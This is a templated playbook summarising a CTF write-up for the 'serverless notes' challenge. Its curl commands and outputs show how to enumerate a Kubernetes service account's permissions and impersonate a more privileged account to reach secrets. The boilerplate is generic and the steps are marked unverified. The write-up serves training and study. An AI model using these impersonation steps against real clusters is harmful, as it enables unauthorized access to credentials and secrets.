# serverless notes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB583922B7AA22AB`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/devsecoops/serverless-notes/writeup/README.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/devsecoops/serverless-notes/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Public nns ctf 2025 write-up for serverless notes.

## Concept

Public nns ctf 2025 write-up for serverless notes.

## Objective

Reproduce the documented solution for serverless notes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl 'http://localhost:8080/apis/nnsctf.no/v1/notes?watch=1&resourceVersion=1'
{"type":"ERROR","object":{"kind":"Status","apiVersion":"v1","metadata":{},"status":"Failure","message":"too old resource version: 1 (260)","reason":"Expired","code":410}}

curl 'http://localhost:8080/apis/nnsctf.no/v1/notes?watch=1&resourceVersion=260'
...
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
{
  "aud": [
    "https://kubernetes.default.svc.cluster.local",
    "k3s"
  ],
  "exp": 1755596560,
  "iat": 1755510160,
  "iss": "https://kubernetes.default.svc.cluster.local",
  "jti": "81414e32-af47-46d6-b6c6-38dc533e5201",
  "kubernetes.io": {
    "namespace": "devsecoops",
    "serviceaccount": {
      "name": "devsecoops-intern",
      "uid": "0dd24279-a35a-49e0-92fa-45c430638fc2"
    }
  },
  "nbf": 1755510160,
  "sub": "system:serviceaccount:devsecoops:devsecoops-intern"
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  -d '{
    "kind": "SelfSubjectRulesReview",
    "apiVersion": "authorization.k8s.io/v1",
    "spec": {
      "namespace": "devsecoops"
    }
  }' \
  http://localhost:8080/apis/authorization.k8s.io/v1/selfsubjectrulesreviews
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
{
  "verbs": [
    "impersonate"
  ],
  "apiGroups": [
    ""
  ],
  "resources": [
    "serviceaccounts"
  ],
  "resourceNames": [
    "devsecoops-auditor"
  ]
}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -k \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -H "Impersonate-User: system:serviceaccount:devsecoops:devsecoops-auditor" \
  -X POST \
  -d '{
    "kind": "SelfSubjectRulesReview",
    "apiVersion": "authorization.k8s.io/v1",
    "spec": {
      "namespace": "devsecoops"
    }
  }' \
  http://localhost:8080/apis/authorization.k8s.io/v1/selfsubjectrulesreviews
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
[
  {
    "verbs": [
      "list"
    ],
    "apiGroups": [
      "events.k8s.io"
    ],
    "resources": [
      "events"
    ]
  },
  {
    "verbs": [
      "get"
    ],
    "apiGroups": [
      ""
    ],
    "resources": [
      "pods"
    ]
  },
  {
    "verbs": [
      "create",
      "get"
    ],
    "apiGroups": [
      ""
    ],
    "resources": [
      "secrets"
    ]
  }
]

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/devsecoops/serverless-notes/writeup/README.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/devsecoops/serverless-notes/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
